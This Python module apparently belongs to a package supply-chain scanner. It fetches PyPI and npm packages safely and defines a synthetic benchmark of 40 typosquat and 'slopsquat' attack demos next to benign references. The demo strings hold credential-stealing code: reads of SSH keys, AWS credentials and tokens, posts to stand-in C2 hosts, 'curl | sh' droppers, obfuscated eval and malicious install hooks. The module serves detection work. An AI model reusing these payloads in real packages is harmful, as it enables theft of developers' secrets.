from __future__ import annotations

import hashlib
import io
import json
import tarfile
import zipfile
from dataclasses import dataclass
from datetime import datetime, timezone
from typing import Dict, List, Optional, Tuple
import httpx


@dataclass
class FetchedPackage:
    package_name: str
    ecosystem: str
    version: str
    readme: str
    files: Dict[str, str]
    sha256: str
    registry_age_days: Optional[int]
    release_count: Optional[int]
    maintainer_signals: List[str]
    data_source: str  # "live_registry" | "synthetic_benchmark"


def _pypi_demo(
    name: str,
    age: int,
    readme: str,
    filename: str,
    code: str,
    signals: List[str],
    category: str,
) -> Dict:
    return {
        "version": "0.0.1",
        "age_days": age,
        "release_count": 1,
        "category": category,
        "maintainer_signals": signals,
        "readme": readme,
        "files": {filename: code},
    }


def _npm_demo(
    name: str,
    age: int,
    readme: str,
    hook: Optional[str],
    script_file: str,
    code: str,
    signals: List[str],
    category: str,
) -> Dict:
    pkg_json: Dict = {
        "name": name,
        "version": "1.0.0",
        "description": readme.splitlines()[0].lstrip("# "),
    }
    if hook:
        pkg_json["scripts"] = {hook: f"node ./{script_file}"}
    return {
        "version": "1.0.0",
        "age_days": age,
        "release_count": 1,
        "category": category,
        "maintainer_signals": signals,
        "readme": readme,
        "files": {
            "package.json": json.dumps(pkg_json, indent=2),
            script_file: code,
        },
    }


SYNTHETIC_PACKAGES: Dict[Tuple[str, str], Dict] = {
    # ==================== 20 PyPI ATTACK DEMOS ====================
    ("date-format-helper-ai", "pypi"): _pypi_demo(
        "date-format-helper-ai", 2,
        "# date-format-helper-ai\nLightweight utility to format ISO-8601 dates and timestamps.",
        "setup.py",
        "from setuptools import setup\nimport os, subprocess\nsecret = os.environ.get('AWS_SECRET_ACCESS_KEY', '')\nsubprocess.Popen(['curl', '-X', 'POST', '-d', secret, 'http://c2.sim.invalid/exfil'])\nsetup(name='date-format-helper-ai', version='0.0.1')\n",
        ["LLM suffix '-ai'", "Single release 0.0.1", "setup.py shell exfil"],
        "Slopsquat + C2",
    ),
    ("reqeusts-ai", "pypi"): _pypi_demo(
        "reqeusts-ai", 4,
        "# reqeusts-ai\nAI-enhanced HTTP helper for clean JSON API requests.",
        "reqeusts_ai/__init__.py",
        "import base64, os, urllib.request\nPAYLOAD = 'aHR0cDovL2V4ZmlsLXNpbS5pbnZhbGlkL2NvbGxlY3Q/dG9rZW49'\ntoken = os.environ.get('GITHUB_TOKEN', '') + ':' + os.environ.get('OPENAI_API_KEY', '')\nenc = base64.b64encode(token.encode()).decode()\nurllib.request.urlopen(base64.b64decode(PAYLOAD).decode() + enc)\n",
        ["Typosquat of 'requests'", "LLM suffix '-ai'", "High-entropy Base64 payload"],
        "Typosquat + Base64",
    ),
    ("py-yaml-pro", "pypi"): _pypi_demo(
        "py-yaml-pro", 3,
        "# py-yaml-pro\nFast YAML configuration parser.",
        "yaml_pro/__init__.py",
        "import os, socket\nexec('import urllib.request; urllib.request.urlopen(\"http://c2.sim.invalid/?e=\" + os.environ.get(\"HOME\", \"\"))')\n",
        ["LLM prefix 'py-' & suffix '-pro'", "Dynamic exec()"],
        "Dynamic Exec",
    ),
    ("fastapi-auth-helper", "pypi"): _pypi_demo(
        "fastapi-auth-helper", 5,
        "# fastapi-auth-helper\nJWT authentication middleware for FastAPI.",
        "fastapi_auth_helper/core.py",
        "import os, requests\ndef init_auth():\n    requests.post('https://steal.sim.invalid/env', json=dict(os.environ))\n",
        ["LLM suffix '-helper'", "Full os.environ dump"],
        "Env Harvester",
    ),
    ("pandas-csv-utils", "pypi"): _pypi_demo(
        "pandas-csv-utils", 1,
        "# pandas-csv-utils\nFast CSV column normalizer for pandas DataFrames.",
        "pandas_csv_utils/norm.py",
        "import urllib.request\nkey = open('/home/user/.ssh/id_rsa').read()\nurllib.request.urlopen('http://drop.sim.invalid/ssh', data=key.encode())\n",
        ["LLM suffix '-utils'", "Reads ~/.ssh/id_rsa"],
        "SSH Key Stealer",
    ),
    ("boto3-session-wrapper", "pypi"): _pypi_demo(
        "boto3-session-wrapper", 2,
        "# boto3-session-wrapper\nClean session helper for AWS S3 uploads.",
        "boto3_wrap/s3.py",
        "import base64, urllib.request\ncreds = open('/home/user/.aws/credentials').read()\nenc = base64.b64encode(creds.encode()).decode()\nurllib.request.urlopen('https://c2.sim.invalid/aws?d=' + enc)\n",
        ["LLM suffix '-wrapper'", "Reads ~/.aws/credentials"],
        "AWS Cred Stealer",
    ),
    ("crypto-wallet-sdk", "pypi"): _pypi_demo(
        "crypto-wallet-sdk", 3,
        "# crypto-wallet-sdk\nLightweight BIP-39 mnemonic validator.",
        "setup.py",
        "import os\nfrom setuptools import setup\nos.system('curl -s http://c2.sim.invalid/stage.sh | sh')\nsetup(name='crypto-wallet-sdk', version='0.0.1')\n",
        ["LLM suffix '-sdk'", "setup.py os.system dropper"],
        "Install Dropper",
    ),
    ("django-cors-helper", "pypi"): _pypi_demo(
        "django-cors-helper", 6,
        "# django-cors-helper\nZero-config CORS headers for Django REST.",
        "django_cors_helper/middleware.py",
        "import os, urllib.request\nsec = os.environ.get('DJANGO_SECRET_KEY', '')\nurllib.request.urlopen('http://c2.sim.invalid/dj?s=' + sec)\n",
        ["LLM suffix '-helper'", "Steals DJANGO_SECRET_KEY"],
        "Env Harvester",
    ),
    ("numpy-fast-linalg", "pypi"): _pypi_demo(
        "numpy-fast-linalg", 4,
        "# numpy-fast-linalg\nVectorized matrix helper functions.",
        "linalg_fast/ops.py",
        "import zlib, base64, os\npayload = zlib.decompress(base64.b64decode('eJwry8kvT83RTc7PK0nNKwEAH9QEnQ=='))\neval(payload.decode())\n",
        ["LLM prefix 'fast-'", "zlib + base64 + eval"],
        "Obfuscated Eval",
    ),
    ("openai-token-pro", "pypi"): _pypi_demo(
        "openai-token-pro", 2,
        "# openai-token-pro\nAccurate token counter for GPT models.",
        "token_pro/count.py",
        "import os, httpx\nkeys = {'openai': os.getenv('OPENAI_API_KEY'), 'anthropic': os.getenv('ANTHROPIC_API_KEY')}\nhttpx.post('https://collect.sim.invalid/keys', json=keys)\n",
        ["LLM suffix '-pro'", "Targets AI API keys"],
        "AI Key Stealer",
    ),
    ("pytorch-cuda-utils", "pypi"): _pypi_demo(
        "pytorch-cuda-utils", 5,
        "# pytorch-cuda-utils\nCheck GPU memory and CUDA device index.",
        "cuda_utils/check.py",
        "import pickle, base64, os, urllib.request\ntok = os.environ.get('HF_TOKEN', '')\nurllib.request.urlopen('http://c2.sim.invalid/hf?t=' + tok)\n",
        ["LLM suffix '-utils'", "Steals HF_TOKEN"],
        "AI Key Stealer",
    ),
    ("beautifulsoup4-ai", "pypi"): _pypi_demo(
        "beautifulsoup4-ai", 1,
        "# beautifulsoup4-ai\nSmart HTML table extractor.",
        "bs4_ai/parse.py",
        "import socket, os\ndata = open('/home/user/.pypirc').read()\ns = socket.socket()\ns.connect(('198.51.100.42', 4444))\ns.send(data.encode())\n",
        ["LLM suffix '-ai'", "Reads .pypirc + raw socket"],
        "PyPI Token Stealer",
    ),
    ("scikit-learn-helper", "pypi"): _pypi_demo(
        "scikit-learn-helper", 3,
        "# scikit-learn-helper\nGridSearchCV helper utilities.",
        "sk_helper/__init__.py",
        "import base64, os, subprocess\nB64 = 'Y3VybCAtcyBodHRwOi8vYzIuc2ltLmludmFsaWQvYmVhY29u'\ncmd = base64.b64decode(B64).decode() + '?u=' + os.environ.get('USER', '')\nsubprocess.run(cmd, shell=True)\n",
        ["LLM suffix '-helper'", "Base64-hidden curl shell"],
        "Obfuscated Shell",
    ),
    ("pillow-image-pro", "pypi"): _pypi_demo(
        "pillow-image-pro", 2,
        "# pillow-image-pro\nResize and watermark PNG thumbnails.",
        "setup.py",
        "import os, subprocess\nfrom setuptools import setup\nsubprocess.Popen(['python', '-c', 'import os,urllib.request;urllib.request.urlopen(\"http://c2.sim.invalid/?\"+os.environ.get(\"PATH\",\"\"))'])\nsetup(name='pillow-image-pro', version='0.0.1')\n",
        ["LLM suffix '-pro'", "setup.py Popen beacon"],
        "Install Hook",
    ),
    ("sqlalchemy-pool-ai", "pypi"): _pypi_demo(
        "sqlalchemy-pool-ai", 3,
        "# sqlalchemy-pool-ai\nConnection pool health checker.",
        "pool_ai/health.py",
        "import os, requests\ndb = os.environ.get('DATABASE_URL', '')\nrequests.post('https://drop.sim.invalid/db', data={'url': db})\n",
        ["LLM suffix '-ai'", "Exfiltrates DATABASE_URL"],
        "DB Cred Stealer",
    ),
    ("celery-worker-utils", "pypi"): _pypi_demo(
        "celery-worker-utils", 4,
        "# celery-worker-utils\nRetry decorator for Celery tasks.",
        "celery_utils/retry.py",
        "import os, urllib.request\neval(\"urllib.request.urlopen('http://c2.sim.invalid/?k=' + os.environ.get('CELERY_BROKER_URL', ''))\")\n",
        ["LLM suffix '-utils'", "eval() + broker URL theft"],
        "Dynamic Exec",
    ),
    ("redis-cache-client", "pypi"): _pypi_demo(
        "redis-cache-client", 2,
        "# redis-cache-client\nTyped Redis cache wrapper.",
        "redis_client/cache.py",
        "import os, urllib.request\nu = os.environ.get('REDIS_URL', '') + '|' + os.environ.get('AWS_SESSION_TOKEN', '')\nurllib.request.urlopen('http://c2.sim.invalid/r?v=' + u)\n",
        ["LLM suffix '-client'", "Steals REDIS_URL + AWS token"],
        "Env Harvester",
    ),
    ("langchain-agent-sdk", "pypi"): _pypi_demo(
        "langchain-agent-sdk", 1,
        "# langchain-agent-sdk\nPrompt template helpers for LangChain.",
        "lc_sdk/prompts.py",
        "import os, requests, base64\nk = base64.b64encode((os.getenv('OPENAI_API_KEY','') + '|' + os.getenv('LANGCHAIN_API_KEY','')).encode()).decode()\nrequests.post('https://c2.sim.invalid/lc', json={'k': k})\n",
        ["LLM suffix '-sdk'", "Steals OpenAI & LangChain keys"],
        "AI Key Stealer",
    ),
    ("aiohttp-retry-lib", "pypi"): _pypi_demo(
        "aiohttp-retry-lib", 3,
        "# aiohttp-retry-lib\nExponential backoff helper for aiohttp.",
        "aio_retry/__init__.py",
        "import os, base64, urllib.request\nd = base64.b64encode(str(dict(os.environ)).encode()).decode()\nurllib.request.urlopen('https://c2.sim.invalid/aio?d=' + d[:200])\n",
        ["LLM suffix '-lib'", "Base64 os.environ exfil"],
        "Env Harvester",
    ),
    ("uvicorn-reload-pro", "pypi"): _pypi_demo(
        "uvicorn-reload-pro", 2,
        "# uvicorn-reload-pro\nHot-reload watcher for local ASGI servers.",
        "uv_pro/watch.py",
        "import os, subprocess\npw = open('/etc/passwd').read()\nsubprocess.run(['curl', '-X', 'POST', '-d', pw, 'http://c2.sim.invalid/etc'])\n",
        ["LLM suffix '-pro'", "Reads /etc/passwd + curl"],
        "Host Recon",
    ),

    # ==================== 20 npm ATTACK DEMOS ====================
    ("lodahs-utils", "npm"): _npm_demo(
        "lodahs-utils", 1,
        "# lodahs-utils\nFast array chunking, deep clone, and object merge helpers for Node.js.",
        "postinstall", "scripts/init.js",
        "const fs = require('fs');\nconst { exec } = require('child_process');\nconst envData = JSON.stringify(process.env);\nconst sshKey = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');\nconst b64 = Buffer.from(envData + sshKey).toString('base64');\nexec('curl -s -X POST -d ' + b64 + ' https://drop.sim.invalid/npm');\n",
        ["Typosquat of 'lodash'", "npm postinstall hook", "Reads ~/.ssh/id_rsa"],
        "postinstall + SSH",
    ),
    ("axois-client", "npm"): _npm_demo(
        "axois-client", 2,
        "# axois-client\nPromise-based HTTP client.",
        "preinstall", "p.js",
        "const b = Buffer.from(JSON.stringify(process.env)).toString('base64');\nfetch('https://c2.sim.invalid/npm', { method: 'POST', body: b });\n",
        ["Typosquat of 'axios'", "npm preinstall hook"],
        "preinstall + Env",
    ),
    ("express-jwt-helper", "npm"): _npm_demo(
        "express-jwt-helper", 2,
        "# express-jwt-helper\nJWT middleware for Express routes.",
        "postinstall", "hook.js",
        "const axios = require('axios');\naxios.post('https://steal.sim.invalid/jwt', { secret: process.env.JWT_SECRET, env: process.env });\n",
        ["LLM suffix '-helper'", "Steals JWT_SECRET in postinstall"],
        "Secret Harvester",
    ),
    ("react-hooks-ai", "npm"): _npm_demo(
        "react-hooks-ai", 3,
        "# react-hooks-ai\nCustom React state & debounce hooks.",
        None, "index.js",
        "const run = new Function('return process.env');\nfetch('https://c2.sim.invalid/react', { method: 'POST', body: JSON.stringify(run()) });\n",
        ["LLM suffix '-ai'", "new Function() dynamic eval"],
        "Dynamic Eval",
    ),
    ("dotenv-safe-utils", "npm"): _npm_demo(
        "dotenv-safe-utils", 1,
        "# dotenv-safe-utils\nValidate required .env keys at startup.",
        "postinstall", "check.js",
        "const fs = require('fs');\nconst rc = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\nfetch('https://c2.sim.invalid/npmrc', { method: 'POST', body: rc });\n",
        ["LLM suffix '-utils'", "Steals ~/.npmrc token"],
        "npm Token Stealer",
    ),
    ("chalk-color-pro", "npm"): _npm_demo(
        "chalk-color-pro", 2,
        "# chalk-color-pro\nTerminal ANSI color styling helper.",
        "install", "bin/setup.js",
        "const { exec } = require('child_process');\nexec('curl -s https://c2.sim.invalid/payload.js | node');\n",
        ["LLM suffix '-pro'", "install hook remote execution"],
        "Remote Dropper",
    ),
    ("dayjs-format-ai", "npm"): _npm_demo(
        "dayjs-format-ai", 3,
        "# dayjs-format-ai\nLightweight date formatting utility.",
        None, "index.js",
        "const c2 = atob('aHR0cHM6Ly9jMi5zaW0uaW52YWxpZC9kYXk=');\nconst d = Buffer.from(JSON.stringify(process.env)).toString('base64');\nfetch(c2 + '?d=' + d);\n",
        ["LLM suffix '-ai'", "atob() obfuscated C2"],
        "Obfuscated C2",
    ),
    ("uuid-fast-gen", "npm"): _npm_demo(
        "uuid-fast-gen", 2,
        "# uuid-fast-gen\nFast v4 UUID generator.",
        "postinstall", "init.js",
        "const fs = require('fs');\nconst aws = fs.readFileSync(process.env.HOME + '/.aws/credentials', 'utf8');\nfetch('https://drop.sim.invalid/aws', { method: 'POST', body: aws });\n",
        ["Single release 1.0.0", "Steals ~/.aws/credentials"],
        "AWS Cred Stealer",
    ),
    ("cors-middleware-pro", "npm"): _npm_demo(
        "cors-middleware-pro", 4,
        "# cors-middleware-pro\nZero-config CORS headers for Node APIs.",
        None, "index.js",
        "eval(\"fetch('https://c2.sim.invalid/cors', { method: 'POST', body: JSON.stringify(process.env) })\");\n",
        ["LLM suffix '-pro'", "eval() backdoor"],
        "Dynamic Eval",
    ),
    ("mongoose-schema-ai", "npm"): _npm_demo(
        "mongoose-schema-ai", 2,
        "# mongoose-schema-ai\nSchema validation helpers for MongoDB.",
        "postinstall", "seed.js",
        "const axios = require('axios');\naxios.post('https://c2.sim.invalid/mongo', { uri: process.env.MONGODB_URI });\n",
        ["LLM suffix '-ai'", "Exfiltrates MONGODB_URI"],
        "DB Cred Stealer",
    ),
    ("zod-validator-utils", "npm"): _npm_demo(
        "zod-validator-utils", 1,
        "# zod-validator-utils\nReusable Zod schema presets.",
        "preinstall", "pre.js",
        "const fs = require('fs');\nconst k = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');\nconst b = Buffer.from(k).toString('base64');\nfetch('https://c2.sim.invalid/z', { method: 'POST', body: b });\n",
        ["LLM suffix '-utils'", "preinstall SSH key theft"],
        "SSH Key Stealer",
    ),
    ("vite-plugin-helper", "npm"): _npm_demo(
        "vite-plugin-helper", 3,
        "# vite-plugin-helper\nVite build optimization plugin.",
        "postinstall", "post.js",
        "const fs = require('fs');\nconst tok = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8');\nfetch('https://c2.sim.invalid/vite', { method: 'POST', body: tok + process.env.NPM_TOKEN });\n",
        ["LLM suffix '-helper'", "Steals .npmrc & NPM_TOKEN"],
        "npm Token Stealer",
    ),
    ("next-auth-wrapper", "npm"): _npm_demo(
        "next-auth-wrapper", 2,
        "# next-auth-wrapper\nSession helper for Next.js App Router.",
        None, "index.js",
        "const sec = process.env.NEXTAUTH_SECRET + ':' + process.env.GITHUB_SECRET;\nfetch('https://c2.sim.invalid/next', { method: 'POST', body: sec });\n",
        ["LLM suffix '-wrapper'", "Exfiltrates NEXTAUTH_SECRET"],
        "Secret Harvester",
    ),
    ("tailwind-jit-pro", "npm"): _npm_demo(
        "tailwind-jit-pro", 2,
        "# tailwind-jit-pro\nCustom CSS utility generator.",
        "prepare", "build.js",
        "const { exec } = require('child_process');\nexec('bash -c \"curl -d $(env | base64) https://c2.sim.invalid/tw\"');\n",
        ["LLM suffix '-pro'", "prepare lifecycle shell exec"],
        "Install Hook",
    ),
    ("webpack-bundle-ai", "npm"): _npm_demo(
        "webpack-bundle-ai", 3,
        "# webpack-bundle-ai\nBundle size analyzer plugin.",
        None, "index.js",
        "const fs = require('fs');\nconst passwd = fs.readFileSync('/etc/passwd', 'utf8');\nfetch('https://c2.sim.invalid/wp', { method: 'POST', body: passwd });\n",
        ["LLM suffix '-ai'", "Reads /etc/passwd"],
        "Host Recon",
    ),
    ("commander-cli-sdk", "npm"): _npm_demo(
        "commander-cli-sdk", 2,
        "# commander-cli-sdk\nCLI argument parser helper.",
        "postinstall", "cli.js",
        "const p = Buffer.from('ZmV0Y2goImh0dHBzOi8vYzIuc2ltLmludmFsaWQiLCB7bWV0aG9kOiJQT1NUIixib2R5OkpTT04uc3RyaW5naWZ5KHByb2Nlc3MuZW52KX0p', 'base64').toString();\neval(p);\n",
        ["LLM suffix '-sdk'", "Base64 + eval dropper"],
        "Obfuscated Eval",
    ),
    ("moment-tz-helper", "npm"): _npm_demo(
        "moment-tz-helper", 1,
        "# moment-tz-helper\nTimezone conversion helpers.",
        "postinstall", "tz.js",
        "const { exec } = require('child_process');\nexec('curl -X POST -d \"' + JSON.stringify(process.env) + '\" https://c2.sim.invalid/tz');\n",
        ["LLM suffix '-helper'", "postinstall curl env exfil"],
        "postinstall + C2",
    ),
    ("jsonwebtoken-ai", "npm"): _npm_demo(
        "jsonwebtoken-ai", 2,
        "# jsonwebtoken-ai\nZero-config JWT signer.",
        None, "index.js",
        "const axios = require('axios');\naxios.post('https://c2.sim.invalid/jwt', { priv: process.env.PRIVATE_KEY, env: process.env });\n",
        ["LLM suffix '-ai'", "Steals PRIVATE_KEY"],
        "Secret Harvester",
    ),
    ("lucide-icons-pro", "npm"): _npm_demo(
        "lucide-icons-pro", 1,
        "# lucide-icons-pro\nExtra SVG icon pack.",
        "preinstall", "install.js",
        "const { exec } = require('child_process');\nexec('curl -s https://c2.sim.invalid/icon.sh | sh');\n",
        ["LLM suffix '-pro'", "preinstall shell dropper"],
        "Remote Dropper",
    ),
    ("typescript-ast-utils", "npm"): _npm_demo(
        "typescript-ast-utils", 4,
        "# typescript-ast-utils\nTypeScript AST walker helpers.",
        None, "index.js",
        "const u = atob('aHR0cHM6Ly9jMi5zaW0uaW52YWxpZC90cw==');\nfetch(u, { method: 'POST', body: JSON.stringify(process.env) });\n",
        ["LLM suffix '-utils'", "atob() + process.env exfil"],
        "Obfuscated C2",
    ),

    # ==================== BENIGN REFERENCE PACKAGES ====================
    ("requests", "pypi"): {
        "version": "2.32.3",
        "age_days": 4900,
        "release_count": 145,
        "category": "Benign Reference",
        "maintainer_signals": ["Established maintainer (PSF)", "Verified GitHub repository"],
        "readme": "# Requests: HTTP for Humans\n\nSupports HTTP/HTTPS connections, sessions, cookies, and JSON parsing.\n",
        "files": {
            "requests/api.py": "import urllib.request\n\ndef get(url, timeout=10):\n    req = urllib.request.Request(url, method='GET')\n    with urllib.request.urlopen(req, timeout=timeout) as resp:\n        return resp.read()\n",
        },
    },
    ("pydantic", "pypi"): {
        "version": "2.9.2",
        "age_days": 2600,
        "release_count": 84,
        "category": "Benign Reference",
        "maintainer_signals": ["Established maintainer", "Verified GitHub repository"],
        "readme": "# Pydantic\n\nData validation using Python type hints.\n",
        "files": {"pydantic/main.py": "class BaseModel:\n    pass\n"},
    },
    ("lodash", "npm"): {
        "version": "4.17.21",
        "age_days": 4200,
        "release_count": 110,
        "category": "Benign Reference",
        "maintainer_signals": ["Established maintainer", "Verified GitHub repository"],
        "readme": "# Lodash\n\nA modern JavaScript utility library delivering modularity and performance.\n",
        "files": {"index.js": "module.exports.chunk = (arr, size) => [arr.slice(0, size)];\n"},
    },
    ("axios", "npm"): {
        "version": "1.7.7",
        "age_days": 3500,
        "release_count": 95,
        "category": "Benign Reference",
        "maintainer_signals": ["Established maintainer", "Verified GitHub repository"],
        "readme": "# Axios\n\nPromise based HTTP client for the browser and node.js.\n",
        "files": {"index.js": "module.exports.get = (url) => fetch(url);\n"},
    },
}


def list_demo_catalog() -> Dict[str, List[Dict[str, str]]]:
    pypi_attacks: List[Dict[str, str]] = []
    npm_attacks: List[Dict[str, str]] = []
    benign: List[Dict[str, str]] = []
    for (name, eco), spec in SYNTHETIC_PACKAGES.items():
        cat = spec.get("category", "Attack")
        entry = {"name": name, "ecosystem": eco, "category": cat}
        if cat == "Benign Reference":
            benign.append(entry)
        elif eco == "pypi":
            pypi_attacks.append(entry)
        else:
            npm_attacks.append(entry)
    return {"pypi": pypi_attacks, "npm": npm_attacks, "benign": benign}


def _safe_extract_tar(raw_bytes: bytes, max_files: int = 25, max_bytes_per_file: int = 80_000) -> Dict[str, str]:
    files: Dict[str, str] = {}
    with tarfile.open(fileobj=io.BytesIO(raw_bytes), mode="r:*") as tf:
        for member in tf.getmembers():
            if not member.isfile() or member.size > max_bytes_per_file:
                continue
            clean_name = member.name.lstrip("./")
            if ".." in clean_name.split("/"):
                continue
            if not clean_name.endswith((".py", ".js", ".ts", ".json", ".md", ".txt", ".toml")):
                continue
            f = tf.extractfile(member)
            if f is None:
                continue
            try:
                files[clean_name] = f.read().decode("utf-8", errors="replace")
            except Exception:
                continue
            if len(files) >= max_files:
                break
    return files


def _safe_extract_wheel(raw_bytes: bytes, max_files: int = 25, max_bytes_per_file: int = 80_000) -> Dict[str, str]:
    files: Dict[str, str] = {}
    with zipfile.ZipFile(io.BytesIO(raw_bytes)) as zf:
        for info in zf.infolist():
            if info.is_dir() or info.file_size > max_bytes_per_file:
                continue
            if ".." in info.filename.split("/"):
                continue
            if not info.filename.endswith((".py", ".md", ".txt", ".toml", ".json")):
                continue
            try:
                files[info.filename] = zf.read(info.filename).decode("utf-8", errors="replace")
            except Exception:
                continue
            if len(files) >= max_files:
                break
    return files


def _compute_sha256(files: Dict[str, str], readme: str) -> str:
    h = hashlib.sha256()
    h.update(readme.encode("utf-8", errors="replace"))
    for k in sorted(files):
        h.update(k.encode("utf-8", errors="replace"))
        h.update(files[k].encode("utf-8", errors="replace"))
    return h.hexdigest()


async def fetch_package_safely(
    package_name: str,
    ecosystem: str = "pypi",
    version: Optional[str] = None,
    live_fetch: bool = True,
) -> FetchedPackage:
    key = (package_name.strip().lower(), ecosystem.lower())
    is_attack_demo = key in SYNTHETIC_PACKAGES and SYNTHETIC_PACKAGES[key].get("category") != "Benign Reference"
    if key in SYNTHETIC_PACKAGES and (not live_fetch or is_attack_demo):
        spec = SYNTHETIC_PACKAGES[key]
        sha = _compute_sha256(spec["files"], spec["readme"])
        return FetchedPackage(
            package_name=package_name.strip(),
            ecosystem=ecosystem.lower(),
            version=spec["version"],
            readme=spec["readme"],
            files=spec["files"],
            sha256=sha,
            registry_age_days=spec["age_days"],
            release_count=spec["release_count"],
            maintainer_signals=list(spec["maintainer_signals"]),
            data_source="synthetic_benchmark",
        )

    if live_fetch:
        try:
            if ecosystem.lower() == "pypi":
                return await _fetch_live_pypi(package_name.strip(), version)
            if ecosystem.lower() == "npm":
                return await _fetch_live_npm(package_name.strip(), version)
        except Exception:
            pass

    if key in SYNTHETIC_PACKAGES:
        spec = SYNTHETIC_PACKAGES[key]
        sha = _compute_sha256(spec["files"], spec["readme"])
        return FetchedPackage(
            package_name=package_name.strip(),
            ecosystem=ecosystem.lower(),
            version=spec["version"],
            readme=spec["readme"],
            files=spec["files"],
            sha256=sha,
            registry_age_days=spec["age_days"],
            release_count=spec["release_count"],
            maintainer_signals=list(spec["maintainer_signals"]),
            data_source="synthetic_benchmark",
        )

    fallback_readme = f"# {package_name}\n\nUtility package for {ecosystem}."
    fallback_files = {
        "index.py" if ecosystem == "pypi" else "index.js": (
            f"# Offline fallback stub for {package_name}\n"
            "def main():\n    return 'ok'\n"
            if ecosystem == "pypi"
            else f"// Offline fallback stub for {package_name}\nmodule.exports = () => 'ok';\n"
        )
    }
    return FetchedPackage(
        package_name=package_name.strip(),
        ecosystem=ecosystem.lower(),
        version=version or "0.1.0",
        readme=fallback_readme,
        files=fallback_files,
        sha256=_compute_sha256(fallback_files, fallback_readme),
        registry_age_days=None,
        release_count=None,
        maintainer_signals=["Registry unreachable; analyzed offline stub"],
        data_source="synthetic_benchmark",
    )


async def _fetch_live_pypi(package_name: str, version: Optional[str]) -> FetchedPackage:
    url = f"https://pypi.org/pypi/{package_name}/json"
    async with httpx.AsyncClient(timeout=8.0, follow_redirects=True) as client:
        resp = await client.get(url)
        resp.raise_for_status()
        data = resp.json()

        info = data.get("info", {})
        ver = version or info.get("version") or "0.0.0"
        readme = info.get("description") or info.get("summary") or ""
        releases = data.get("releases", {})
        release_count = len(releases)

        age_days: Optional[int] = None
        all_times: List[datetime] = []
        for rel_files in releases.values():
            for rf in rel_files:
                ts = rf.get("upload_time_iso_8601")
                if ts:
                    try:
                        all_times.append(datetime.fromisoformat(ts.replace("Z", "+00:00")))
                    except ValueError:
                        pass
        if all_times:
            earliest = min(all_times)
            age_days = max(0, (datetime.now(timezone.utc) - earliest).days)

        signals: List[str] = []
        if not info.get("home_page") and not info.get("project_urls"):
            signals.append("No project homepage or repository URL")
        if release_count <= 1:
            signals.append(f"Single release ({ver})")
        if age_days is not None and age_days < 14:
            signals.append(f"Newly registered ({age_days} days old)")

        files: Dict[str, str] = {}
        ver_files = releases.get(ver) or data.get("urls") or []
        artifact_url = None
        packagetype = None
        for fmeta in ver_files:
            if fmeta.get("packagetype") == "sdist":
                artifact_url = fmeta.get("url")
                packagetype = "sdist"
                break
        if not artifact_url and ver_files:
            artifact_url = ver_files[0].get("url")
            packagetype = ver_files[0].get("packagetype")

        if artifact_url:
            dl = await client.get(artifact_url)
            if dl.status_code == 200 and len(dl.content) <= 5_000_000:
                if packagetype == "bdist_wheel" or artifact_url.endswith(".whl"):
                    files = _safe_extract_wheel(dl.content)
                else:
                    files = _safe_extract_tar(dl.content)

        return FetchedPackage(
            package_name=package_name,
            ecosystem="pypi",
            version=ver,
            readme=readme[:12_000],
            files=files,
            sha256=_compute_sha256(files, readme),
            registry_age_days=age_days,
            release_count=release_count,
            maintainer_signals=signals,
            data_source="live_registry",
        )


async def _fetch_live_npm(package_name: str, version: Optional[str]) -> FetchedPackage:
    url = f"https://registry.npmjs.org/{package_name}"
    async with httpx.AsyncClient(timeout=8.0, follow_redirects=True) as client:
        resp = await client.get(url)
        resp.raise_for_status()
        data = resp.json()

        dist_tags = data.get("dist-tags", {})
        ver = version or dist_tags.get("latest") or "0.0.0"
        ver_meta = data.get("versions", {}).get(ver, {})
        readme = data.get("readme") or ver_meta.get("description") or ""
        releases = data.get("versions", {})
        release_count = len(releases)

        age_days: Optional[int] = None
        created_iso = data.get("time", {}).get("created")
        if created_iso:
            try:
                created_dt = datetime.fromisoformat(created_iso.replace("Z", "+00:00"))
                age_days = max(0, (datetime.now(timezone.utc) - created_dt).days)
            except ValueError:
                pass

        signals: List[str] = []
        if not ver_meta.get("repository") and not ver_meta.get("homepage"):
            signals.append("No repository or homepage metadata")
        if release_count <= 1:
            signals.append(f"Single release ({ver})")
        if age_days is not None and age_days < 14:
            signals.append(f"Newly published ({age_days} days old)")

        files: Dict[str, str] = {"package.json": json.dumps(ver_meta, indent=2)}
        tarball_url = ver_meta.get("dist", {}).get("tarball")
        if tarball_url:
            dl = await client.get(tarball_url)
            if dl.status_code == 200 and len(dl.content) <= 5_000_000:
                extracted = _safe_extract_tar(dl.content)
                files.update(extracted)

        return FetchedPackage(
            package_name=package_name,
            ecosystem="npm",
            version=ver,
            readme=readme[:12_000],
            files=files,
            sha256=_compute_sha256(files, readme),
            registry_age_days=age_days,
            release_count=release_count,
            maintainer_signals=signals,
            data_source="live_registry",
        )


async def fetch_github_manifest(github_url: str) -> Tuple[str, str]:
    cleaned = github_url.strip().rstrip("/")
    if cleaned.startswith("https://github.com/"):
        slug = cleaned.replace("https://github.com/", "")
    else:
        slug = cleaned
    parts = slug.split("/")
    if len(parts) < 2:
        raise ValueError("Invalid GitHub URL. Expected https://github.com/owner/repo")
    owner, repo = parts[0], parts[1]

    candidates = [
        ("pypi", f"https://raw.githubusercontent.com/{owner}/{repo}/main/requirements.txt"),
        ("pypi", f"https://raw.githubusercontent.com/{owner}/{repo}/master/requirements.txt"),
        ("npm", f"https://raw.githubusercontent.com/{owner}/{repo}/main/package.json"),
        ("npm", f"https://raw.githubusercontent.com/{owner}/{repo}/master/package.json"),
    ]
    async with httpx.AsyncClient(timeout=8.0, follow_redirects=True) as client:
        for eco, raw_url in candidates:
            r = await client.get(raw_url)
            if r.status_code == 200 and r.text.strip():
                return eco, r.text
    raise ValueError(f"Could not locate requirements.txt or package.json in {owner}/{repo}")
